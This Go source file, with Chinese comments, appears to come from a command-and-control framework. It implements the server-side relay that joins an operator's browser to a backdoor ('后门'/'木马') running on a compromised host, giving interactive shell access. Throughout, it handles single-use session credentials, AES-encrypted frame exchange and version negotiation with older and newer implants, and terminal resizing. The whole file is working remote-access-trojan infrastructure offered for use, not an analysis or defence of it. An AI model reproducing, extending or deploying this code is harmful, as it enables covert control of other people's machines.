// Package pty 实现超级终端会话中继。
//
// 架构：浏览器直连承载终端能力的节点（不经过 master），节点在这里把浏览器与后门
// 两条 WebSocket 用管道对接起来。
//
// 相比旧实现的三点改进：
//   - 会话由节点预建：谁先连上来都不会失败（旧版要求浏览器必须先连，
//     后门后到还能找到管道，顺序反了就直接断开）
//   - 退出统一走 context 取消，不再关闭管道 channel，
//     避免"向已关闭 channel 发送"导致的 panic
//   - 双侧独立凭证：后门侧 16 位会话密钥与操作员侧 token 各不相同、各自单次使用，
//     节点接入密钥（access_key）绝不出现在任何下发给被控端的内容中
//
// 连接形状：ws://<终端节点地址><随机路由>?type=t|c&key=<对应凭证>
// 凭证本身即秘密，节点按凭证反查会话——不把会话标识放到线路上。
package pty

import (
	"context"
	"crypto/rand"
	"encoding/hex"
	"encoding/json"
	"fmt"
	"log"
	"net/http"
	"sync"
	"time"

	"github.com/gin-gonic/gin"
	"github.com/gorilla/websocket"

	"xuantong/pkg/crypto"
	"xuantong/sdk/util"
)

const (
	// defaultSessionTTL 是会话的默认配对窗口：两侧凭证须在该窗口内各使用一次。
	// 一旦双侧完成配对，会话不再按 TTL 回收，直到任一端断开或 master 主动关闭。
	defaultSessionTTL = 10 * time.Minute

	// pingInterval / pongWait 用于检测 WebSocket 半开连接：节点周期性发 ping，
	// 超过 pongWait 没有收到 pong（或任何读事件）就判定对端已失联并结束会话。
	pingInterval = 25 * time.Second
	pongWait     = 60 * time.Second

	// writeWait 是单次 WebSocket 写超时，避免对端停止读取时写协程永久阻塞。
	writeWait = 10 * time.Second

	// maxMessageSize 是单帧上限：终端输入输出都是小片段，1 MiB 足够，
	// 同时防止恶意/异常对端用超大帧撑爆内存。
	maxMessageSize = 1 << 20

	// 终端窗口尺寸控制（浏览器 ↔ pty_worker ↔ 后门）：
	//   - 浏览器用二进制帧发 {"t":"resize","c":cols,"r":rows}
	//   - pty_worker 用 WebSocket Ping 载荷发给后门：vbpty1:resize:<cols>:<rows>
	//   - 后门接入时用 Ping 载荷 vbpty1:hello:resize 声明支持
	// 用 Ping 控制帧而不是数据帧，旧版对端会按 RFC 自动回 Pong、不会把控制串
	// 当成终端输入写进 shell，因此新旧版本可以并存。
	resizeHello  = "vbpty1:hello:resize"
	resizePrefix = "vbpty1:resize:"

	// capabilityProbeWait 是后门侧能力声明的等待窗口。
	//
	// 新版后门连上后的第一条消息是 v3 能力声明帧，旧后门没有这条帧。操作员
	// 首帧必须等「有声明 / 确属旧后门」有结论后再加密下发：读协程应用声明是
	// 异步的，若首帧抢在声明被应用之前按旧格式发出，v3 后门会按格式不匹配
	// 拒收。等待上限 300ms：旧后门只在操作员真的在连上后立刻输入时多等一次，
	// 探测到第一条数据帧或收到声明会立即放行。
	capabilityProbeWait = 300 * time.Millisecond
)

// sessionKeyBytes 是会话密钥的字节长度（AES-128）。
//
// 会话密钥由本节点按会话铸发，编码为 32 个十六进制字符。
const sessionKeyBytes = 16

// upgrader 允许任意来源：浏览器与后门都不带可信 Origin。
var upgrader = websocket.Upgrader{
	ReadBufferSize:   1024,
	WriteBufferSize:  1024,
	HandshakeTimeout: 10 * time.Second,
	CheckOrigin:      func(r *http.Request) bool { return true },
}

// Session 是一次终端会话的双向管道。
type Session struct {
	ID            string        // 会话标识（审计与日志用，不上线路径）
	HostID        string        // 目标主机（审计用）
	Operator      string        // 申请操作员（审计用）
	BeaconKey     string        // 后门侧会话密钥（单次使用；32 个十六进制字符）
	OperatorToken string        // 操作员侧凭证（单次使用）
	TTL           time.Duration // 配对窗口

	// DataKey 是后门侧帧的 AES 密钥（16 字节原始值），由本节点按会话铸发。
	DataKey []byte

	toTrojan   chan []byte    // 浏览器 -> 后门（终端输入）
	fromTrojan chan []byte    // 后门 -> 浏览器（终端输出）
	resizeCh   chan [2]uint16 // 待下发给后门的窗口尺寸（最新值）

	ctx       context.Context
	cancel    context.CancelFunc
	closeOnce sync.Once
	expiresAt time.Time // 配对窗口截止时间（双侧配对后不再生效）

	mu                sync.Mutex
	beaconUsed        bool // 后门侧凭证是否已被消费
	operatorUsed      bool // 操作员侧凭证是否已被消费
	beaconConnected   bool // 后门侧是否已成功建立连接
	operatorConnected bool // 操作员侧是否已成功建立连接
	paired            bool // 双侧是否已完成配对
	ended             bool // 会话是否已结束
	resizeCapable     bool // 后门是否声明支持窗口尺寸调整
	cols, rows        uint16
	hasSize           bool

	// cipherState 记录后门侧声明的密文格式能力（按会话存放，不是包级全局）。
	cipherState *crypto.CipherState
}

// markCipherV2 记录后门侧声明的密文格式能力。
//
// 结论按会话存放（不是包级全局）：能力通告来自后门侧 WebSocket 升级请求头，
// 同一个会话的后门侧与操作员侧走不同通道，格式能力只对后门侧有意义。
func (s *Session) markCipherV2(v2 bool) {
	s.cipherState.SetPeerV2(v2)
}

// cipherVersion2 返回后门侧声明的密文格式能力。
func (s *Session) cipherVersion2() bool {
	return s.cipherState.PeerV2()
}

// close 结束会话。
func (s *Session) close() {
	s.closeOnce.Do(s.cancel)
}

// Done 返回会话结束信号。
func (s *Session) Done() <-chan struct{} { return s.ctx.Done() }

// ExpiresAt 返回配对窗口的截止时间。
// 双侧完成配对后该时间不再具有回收语义（会话持续到任一端断开）。
func (s *Session) ExpiresAt() time.Time { return s.expiresAt }

// expiredAt 报告会话在 now 时刻是否应被回收。
// 只有未完成配对的会话受 TTL 约束；已结束但仍在表里的会话也一并标记回收。
func (s *Session) expiredAt(now time.Time) bool {
	s.mu.Lock()
	defer s.mu.Unlock()
	if s.ended {
		return true
	}
	return !s.paired && now.After(s.expiresAt)
}

// claim 原子地认领某一侧的凭证：已消费过、已过期或已结束则返回 false。
func (s *Session) claim(beaconSide bool) bool {
	s.mu.Lock()
	defer s.mu.Unlock()
	if s.ended {
		return false
	}
	// 未配对的会话超过配对窗口后凭证失效（janitor 尚未扫到也立即拒绝）。
	if !s.paired && time.Now().After(s.expiresAt) {
		return false
	}
	if beaconSide {
		if s.beaconUsed {
			return false
		}
		s.beaconUsed = true
		return true
	}
	if s.operatorUsed {
		return false
	}
	s.operatorUsed = true
	return true
}

// release 在 WebSocket 升级失败时归还凭证：升级失败不算消费，允许对端重试。
func (s *Session) release(beaconSide bool) {
	s.mu.Lock()
	if beaconSide {
		s.beaconUsed = false
	} else {
		s.operatorUsed = false
	}
	s.mu.Unlock()
}

// markConnected 标记某一侧连接已建立；返回本次是否刚好形成双侧配对。
func (s *Session) markConnected(beaconSide bool) bool {
	s.mu.Lock()
	defer s.mu.Unlock()
	if beaconSide {
		s.beaconConnected = true
	} else {
		s.operatorConnected = true
	}
	if !s.paired && s.beaconConnected && s.operatorConnected {
		s.paired = true
		return true
	}
	return false
}

// markEnded 标记会话已结束（此后凭证一律拒绝）。
func (s *Session) markEnded() {
	s.mu.Lock()
	s.ended = true
	s.mu.Unlock()
}

// requestResize 记录浏览器侧的最新窗口尺寸；后门已声明支持时立即排队下发。
func (s *Session) requestResize(cols, rows uint16) {
	s.mu.Lock()
	s.cols, s.rows, s.hasSize = cols, rows, true
	capable := s.resizeCapable
	s.mu.Unlock()
	if capable {
		s.queueResize(cols, rows)
	}
}

// markResizeCapable 由后门的 hello 控制帧触发；已有缓存尺寸时补发一次，
// 避免"浏览器先连、后门后连"时会话的初始尺寸丢失。
func (s *Session) markResizeCapable() {
	s.mu.Lock()
	s.resizeCapable = true
	cols, rows, has := s.cols, s.rows, s.hasSize
	s.mu.Unlock()
	if has {
		s.queueResize(cols, rows)
	}
}

// queueResize 把尺寸放进单槽通道，只保留最新值（尺寸变化频繁时丢弃旧值）。
func (s *Session) queueResize(cols, rows uint16) {
	size := [2]uint16{cols, rows}
	select {
	case s.resizeCh <- size:
		return
	default:
	}
	select {
	case <-s.resizeCh:
	default:
	}
	select {
	case s.resizeCh <- size:
	default:
	}
}

// clientControl 是浏览器二进制控制帧的载荷。
type clientControl struct {
	Type string `json:"t"`
	Cols int    `json:"c"`
	Rows int    `json:"r"`
}

// handleClientControl 处理浏览器侧控制帧（目前只有 resize）。
// 非法载荷静默忽略：控制通道不应影响终端数据通道。
func (s *Session) handleClientControl(msg []byte) {
	var ctl clientControl
	if err := json.Unmarshal(msg, &ctl); err != nil {
		return
	}
	if ctl.Type != "resize" || ctl.Cols <= 0 || ctl.Rows <= 0 || ctl.Cols > 1000 || ctl.Rows > 1000 {
		return
	}
	s.requestResize(uint16(ctl.Cols), uint16(ctl.Rows))
}

// Manager 管理终端端点上的全部终端会话。
type Manager struct {
	ttl time.Duration

	mu         sync.Mutex
	sessions   map[string]*Session // 会话标识 -> 会话
	byBeacon   map[string]*Session // 后门侧密钥 -> 会话
	byOperator map[string]*Session // 操作员侧凭证 -> 会话

	logf func(path, msg string)
}

// NewManager 创建会话管理器。
// ttl 为默认配对窗口，传 0 取默认值。
func NewManager(ttl time.Duration) *Manager {
	if ttl <= 0 {
		ttl = defaultSessionTTL
	}
	m := &Manager{
		ttl:        ttl,
		sessions:   make(map[string]*Session),
		byBeacon:   make(map[string]*Session),
		byOperator: make(map[string]*Session),
	}
	go m.janitor()
	return m
}

// SetLogger 注入落库日志。
func (m *Manager) SetLogger(f func(path, msg string)) { m.logf = f }

func (m *Manager) log(path, msg string) {
	if m.logf != nil {
		m.logf(path, msg)
	}
}

// Create 预建一个会话并返回它：浏览器与后门各自持一条单次使用的凭证
// （后门侧会话密钥、操作员侧 token），节点按凭证反查会话完成配对。
//
// 后门侧密钥由本节点按会话铸发（32 个十六进制字符，解码后 16 字节），
// 仅对该会话有效、配对成功即失效；节点不持任何部署级共享密钥。
//
// ttl 是本次会话的配对窗口，传 0 取 Manager 的默认值。
func (m *Manager) Create(hostID, operator string, ttl time.Duration) (*Session, error) {
	raw := make([]byte, sessionKeyBytes)
	if _, err := rand.Read(raw); err != nil {
		// 随机源不可用是系统级故障：宁可不建会话，也不要拿一把可预测的密钥
		// 去承载终端会话。
		return nil, fmt.Errorf("生成会话密钥失败：%w", err)
	}
	return m.create(hostID, operator, ttl, hex.EncodeToString(raw), raw), nil
}

// create 构造会话：密钥必须在登记索引前定下来，
// 否则 byBeacon 表会指向一个已失效的旧密钥。
func (m *Manager) create(hostID, operator string, ttl time.Duration, beaconKey string, dataKey []byte) *Session {
	if ttl <= 0 {
		ttl = m.ttl
	}
	now := time.Now()
	s := &Session{
		ID:            util.CreateUUID(),
		HostID:        hostID,
		Operator:      operator,
		BeaconKey:     beaconKey,
		DataKey:       dataKey,
		OperatorToken: util.RandomKey(32),
		TTL:           ttl,
		toTrojan:      make(chan []byte, 1024),
		fromTrojan:    make(chan []byte, 1024),
		resizeCh:      make(chan [2]uint16, 1),
		expiresAt:     now.Add(ttl),
		cipherState:   crypto.NewCipherState(),
	}
	s.ctx, s.cancel = context.WithCancel(context.Background())

	m.mu.Lock()
	m.sessions[s.ID] = s
	m.byBeacon[s.BeaconKey] = s
	m.byOperator[s.OperatorToken] = s
	m.mu.Unlock()
	return s
}

// Get 按会话标识取会话。
func (m *Manager) Get(id string) (*Session, bool) {
	m.mu.Lock()
	defer m.mu.Unlock()
	s, ok := m.sessions[id]
	return s, ok
}

// lookup 按凭证反查会话：beaconSide 决定查哪张索引表。
// 已过配对窗口的会话不再返回（即使 janitor 还没扫到）。
func (m *Manager) lookup(key string, beaconSide bool) (*Session, bool) {
	m.mu.Lock()
	defer m.mu.Unlock()
	var s *Session
	if beaconSide {
		s = m.byBeacon[key]
	} else {
		s = m.byOperator[key]
	}
	if s == nil || s.expiredAt(time.Now()) {
		return nil, false
	}
	return s, true
}

// Remove 结束并移除会话（连同两张凭证索引）。
func (m *Manager) Remove(id string) {
	m.RemoveWithReason(id, "会话已关闭")
}

// RemoveWithReason 结束并移除会话，并把结束原因落审计日志。
// 重复调用是安全的：会话已不在表里时直接返回，不会重复记日志。
func (m *Manager) RemoveWithReason(id, reason string) {
	m.mu.Lock()
	s, ok := m.sessions[id]
	if ok {
		delete(m.sessions, id)
		delete(m.byBeacon, s.BeaconKey)
		delete(m.byOperator, s.OperatorToken)
	}
	m.mu.Unlock()
	if !ok {
		return
	}
	s.markEnded()
	s.close()
	m.log("终端会话",
		fmt.Sprintf("会话 %s 结束（%s，主机 %s，操作员 %s）", s.ID, reason, s.HostID, operatorName(s.Operator)))
}

// Count 返回当前会话数。
func (m *Manager) Count() int {
	m.mu.Lock()
	defer m.mu.Unlock()
	return len(m.sessions)
}

// TTL 返回默认配对窗口。
func (m *Manager) TTL() time.Duration {
	return m.ttl
}

// sweepExpired 回收未完成配对且已过配对窗口的会话。
// 已配对会话不受 TTL 约束——长终端会话不会因为运行时间超过 TTL 被误杀。
func (m *Manager) sweepExpired(now time.Time) {
	var expired []*Session
	m.mu.Lock()
	for id, s := range m.sessions {
		if s.expiredAt(now) {
			delete(m.sessions, id)
			delete(m.byBeacon, s.BeaconKey)
			delete(m.byOperator, s.OperatorToken)
			expired = append(expired, s)
		}
	}
	m.mu.Unlock()

	for _, s := range expired {
		s.markEnded()
		s.close()
		m.log("终端会话",
			fmt.Sprintf("会话 %s 结束（未配对超时回收，主机 %s）", s.ID, s.HostID))
	}
}

// janitor 周期回收未配对的过期会话。
func (m *Manager) janitor() {
	ticker := time.NewTicker(time.Minute)
	defer ticker.Stop()
	for now := range ticker.C {
		m.sweepExpired(now)
	}
}

// HandleWS 是终端 WebSocket 入口。
// type=t 为后门侧连接（携带 beacon_key），type=c 为浏览器侧连接（携带 operator token）。
//
// 鉴权：凭证必须能反查到会话、且该侧凭证尚未被消费过。
// 任何一项不满足都拒绝，响应不泄露会话存在性以外的信息。
func (m *Manager) HandleWS(c *gin.Context) {
	clientType := c.Query("type")
	key := c.Query("key")

	var beaconSide bool
	switch clientType {
	case "t":
		beaconSide = true
	case "c":
		beaconSide = false
	default:
		log.Println("未知的终端连接类型：", clientType)
		c.JSON(200, gin.H{"code": 401, "message": "会话无效"})
		return
	}

	session, ok := m.lookup(key, beaconSide)
	if !ok {
		log.Println("终端会话不存在、已过期或凭证无效")
		c.JSON(200, gin.H{"code": 401, "message": "会话无效"})
		return
	}

	// 凭证单次使用：第二次拿同一凭证来连直接拒绝。
	if !session.claim(beaconSide) {
		log.Println("终端会话凭证已被使用或已失效，拒绝连接：", session.ID)
		c.JSON(200, gin.H{"code": 401, "message": "会话无效"})
		return
	}

	// 后门侧的能力通告在升级前读取：只有后门侧走 AES 密文通道，
	// 浏览器侧是明文文本/二进制帧，不经过加密。
	if beaconSide {
		session.markCipherV2(crypto.SupportsCipherV2(c.GetHeader(crypto.CipherHeader)))
	}

	ws, err := upgrader.Upgrade(c.Writer, c.Request, nil)
	if err != nil {
		// 升级失败不算消费凭证，允许对端在配对窗口内重试。
		session.release(beaconSide)
		log.Println("升级为 websocket 错误！:", err.Error())
		return
	}
	defer ws.Close()

	// 半开连接检测：节点周期发 ping，读超时由 pong 续期。
	ws.SetReadLimit(maxMessageSize)
	_ = ws.SetReadDeadline(time.Now().Add(pongWait))
	ws.SetPongHandler(func(string) error {
		return ws.SetReadDeadline(time.Now().Add(pongWait))
	})

	// 后门侧：hello 控制帧声明支持窗口尺寸调整；所有 ping 都要回 pong。
	if beaconSide {
		ws.SetPingHandler(func(appData string) error {
			if appData == resizeHello {
				session.markResizeCapable()
			}
			if err := ws.WriteControl(websocket.PongMessage, []byte(appData), time.Now().Add(writeWait)); err != nil && err != websocket.ErrCloseSent {
				return err
			}
			return nil
		})
	}

	// 凭证认领后、升级完成前会话可能已被关闭（master CloseSession / 对端断开）。
	select {
	case <-session.Done():
		return
	default:
	}

	side := "操作员"
	if beaconSide {
		side = "后门"
	}
	m.log("终端会话", fmt.Sprintf("会话 %s 的%s侧已接入（主机 %s）", session.ID, side, session.HostID))
	if session.markConnected(beaconSide) {
		m.log("终端会话", fmt.Sprintf("会话 %s 已配对（主机 %s）", session.ID, session.HostID))
	}

	go m.pingLoop(ws, session)

	reason := ""
	if beaconSide {
		reason = m.serveTrojan(ws, session)
	} else {
		reason = m.serveClient(ws, session)
	}
	m.RemoveWithReason(session.ID, reason)
}

// pingLoop 周期性发送 ping 并依靠 pong 续期读超时；写失败即结束会话。
func (m *Manager) pingLoop(ws *websocket.Conn, s *Session) {
	ticker := time.NewTicker(pingInterval)
	defer ticker.Stop()
	for {
		select {
		case <-s.Done():
			return
		case <-ticker.C:
			if err := ws.WriteControl(websocket.PingMessage, nil, time.Now().Add(writeWait)); err != nil {
				s.close()
				return
			}
		}
	}
}

// serveClient 对接浏览器：输入是文本帧，输出是二进制帧。
//
// 终端输出必须按原始字节下发（BinaryMessage）：被控端可能吐出任意二进制
// （cat 一个 ELF、命令输出里的控制字节等），而浏览器会校验文本帧必须是
// 合法 UTF-8，非法字节会以 1007 关闭整条连接——表现为终端"卡死"。
// 二进制帧不做编码校验，前端按 Uint8Array 交给 xterm，行为与 SSH 一致。
// 返回会话结束原因，供审计日志使用。
func (m *Manager) serveClient(ws *websocket.Conn, s *Session) string {
	readErr := make(chan string, 1)
	go func() {
		for {
			msgType, msg, err := ws.ReadMessage()
			if err != nil {
				readErr <- "浏览器连接断开"
				return
			}
			// 二进制帧是控制通道（目前只有窗口尺寸），不进入终端输入流。
			if msgType == websocket.BinaryMessage {
				s.handleClientControl(msg)
				continue
			}
			// 空文本帧不转发给后端：它经加密后是一段「明文为空」的合法密文，
			// 后端无法据密文区分「空输入」与「解密失败」，会把合法空明文判成
			// 解密失败并杀掉子进程、关闭连接——整条终端会话就此销毁。
			if len(msg) == 0 {
				continue
			}
			select {
			case <-s.Done():
				readErr <- "会话已结束"
				return
			case s.toTrojan <- msg:
			}
		}
	}()

	for {
		select {
		case <-s.Done():
			return "会话已结束"
		case reason := <-readErr:
			s.close()
			return reason
		case msg := <-s.fromTrojan:
			_ = ws.SetWriteDeadline(time.Now().Add(writeWait))
			// 二进制帧：终端输出是原始字节，不能按文本帧下发（见函数注释）。
			if err := ws.WriteMessage(websocket.BinaryMessage, msg); err != nil {
				s.close()
				return "浏览器连接写入失败"
			}
		}
	}
}

// serveTrojan 对接后门：后门侧数据为 AES 密文，这里负责解密与再加密。
// 返回会话结束原因，供审计日志使用。
func (m *Manager) serveTrojan(ws *websocket.Conn, s *Session) string {
	// 后门侧帧的密钥：本会话铸发的会话密钥（每会话一把，仅对该会话有效）。
	// 后端按 0xB3 第 2 段的同一把密钥加解密，两侧在本会话上必然一致。
	cipherKey := string(s.DataKey)

	// 能力声明探测：新版后门连上后的第一条消息是 v3 能力声明帧；旧后门没有，
	// 第一条消息只可能是终端数据。读协程应用声明是异步的，操作员首帧必须等
	// 「已声明 / 确认旧后门」有结论后再加密下发——否则首帧可能抢在声明被应用
	// 之前按旧格式发出，v3 后门会按格式不匹配拒收。等待上限 capabilityProbeWait，
	// 收到声明或第一条数据帧都会立即放行。
	ready := make(chan struct{})
	var readyOnce sync.Once
	markReady := func() { readyOnce.Do(func() { close(ready) }) }
	probe := time.AfterFunc(capabilityProbeWait, markReady)
	defer probe.Stop()

	readErr := make(chan string, 1)
	go func() {
		// declared 表示已收到能力声明帧：新版后端连上后的第一条消息。
		declared := false
		first := true
		for {
			_, msg, err := ws.ReadMessage()
			if err != nil {
				if websocket.IsCloseError(err, websocket.CloseGoingAway, websocket.CloseAbnormalClosure) {
					log.Println("木马端 superterminal 退出:", err)
				} else {
					log.Println("木马端 superterminal 数据读取错误:", err)
				}
				readErr <- "后门连接断开"
				return
			}
			// 能力声明帧：新版后门连上后的第一条消息，用会话密钥加密，
			// 声明本端支持的密文格式能力。解不开就当旧格式数据帧处理
			// （存量后门），因此向后兼容。
			if !declared {
				if ver, isCap := s.parseCapabilityFrame(string(msg), cipherKey); isCap {
					declared = true
					s.applyCapability(ver)
					if first {
						first = false
						markReady()
					}
					continue
				}
			}
			if first {
				// 第一条不是能力声明帧：确认是旧格式后门，不再等声明。
				first = false
				markReady()
			}
			// 解密判据必须区分「解密失败」与「解密成功但明文为空」：
			// AESDecrypt 对两者都返回空串，用空串判失败会把合法空明文
			// 误报成密钥不匹配并结束会话。
			plain, ok := s.decryptFrame(string(msg), cipherKey)
			if !ok {
				// 解密失败（两侧密钥模式不一致）：不得把字节当作终端输入
				// 投递给被控端，直接以可读原因结束会话。
				readErr <- "终端会话密钥不匹配"
				return
			}
			select {
			case <-s.Done():
				readErr <- "会话已结束"
				return
			case s.fromTrojan <- []byte(plain):
			}
		}
	}()

	for {
		select {
		case <-s.Done():
			return "会话已结束"
		case reason := <-readErr:
			s.close()
			return reason
		case size := <-s.resizeCh:
			// Ping 控制帧携带窗口尺寸，不占终端数据流；旧版后门自动回 Pong 即可。
			payload := fmt.Sprintf("%s%d:%d", resizePrefix, size[0], size[1])
			if err := ws.WriteControl(websocket.PingMessage, []byte(payload), time.Now().Add(writeWait)); err != nil && err != websocket.ErrCloseSent {
				s.close()
				return "后门连接写入失败"
			}
		case msg := <-s.toTrojan:
			// 首帧等能力探测有结论再加密：见函数开头的说明。
			select {
			case <-ready:
			case <-s.Done():
				return "会话已结束"
			}
			// 回帧格式按后门声明的能力选（结论按会话存放）。
			// 未声明的一律用旧格式：旧后门解不开新格式。
			encrypted := s.encryptFrame(string(msg), cipherKey)
			_ = ws.SetWriteDeadline(time.Now().Add(writeWait))
			if err := ws.WriteMessage(websocket.TextMessage, []byte(encrypted)); err != nil {
				s.close()
				return "后门连接写入失败"
			}
		}
	}
}

// operatorName 兜底操作员显示名，避免审计日志出现空值。
func operatorName(name string) string {
	if name == "" {
		return "unknown"
	}
	return name
}

// parseCapabilityFrame 尝试把一条消息解析为能力声明帧。
//
// 返回声明的版本与是否识别为能力声明帧。识别不出时 ok=false，
// 调用方按旧格式数据帧处理（存量后门的第一条消息就是终端输入）。
func (s *Session) parseCapabilityFrame(msg, cipherKey string) (int, bool) {
	plain, ok := crypto.AESDecryptV3(msg, cipherKey,
		crypto.CipherAAD(crypto.CipherAADDirectionRequest, crypto.CipherSubjectFromKey(cipherKey)))
	if !ok {
		return 0, false
	}
	return crypto.ParseCipherCapabilityFrame(plain)
}

// applyCapability 按后端声明的版本设置本会话的密文格式。
func (s *Session) applyCapability(ver int) {
	s.cipherState.SetDeclared(crypto.CipherVersion3Int)
	switch {
	case ver >= crypto.CipherVersion3Int:
		s.cipherState.SetPeerV3(true)
	case ver >= 2:
		s.cipherState.SetPeerV2(true)
	}
}

// encryptFrame 按协商结果加密一帧终端数据。
func (s *Session) encryptFrame(plain, cipherKey string) string {
	return s.cipherState.EncryptAAD(plain, cipherKey,
		crypto.CipherAAD(crypto.CipherAADDirectionResponse, crypto.CipherSubjectFromKey(cipherKey)))
}

// decryptFrame 按协商结果解密一帧终端数据。
func (s *Session) decryptFrame(msg, cipherKey string) (string, bool) {
	if s.cipherState.UsesV3() {
		plain, ok := crypto.AESDecryptV3(msg, cipherKey,
			crypto.CipherAAD(crypto.CipherAADDirectionRequest, crypto.CipherSubjectFromKey(cipherKey)))
		if !ok {
			return "", false
		}
		return plain, true
	}
	plain, ok := crypto.AESDecryptSafe(msg, cipherKey)
	if !ok {
		return "", false
	}
	return plain, true
}
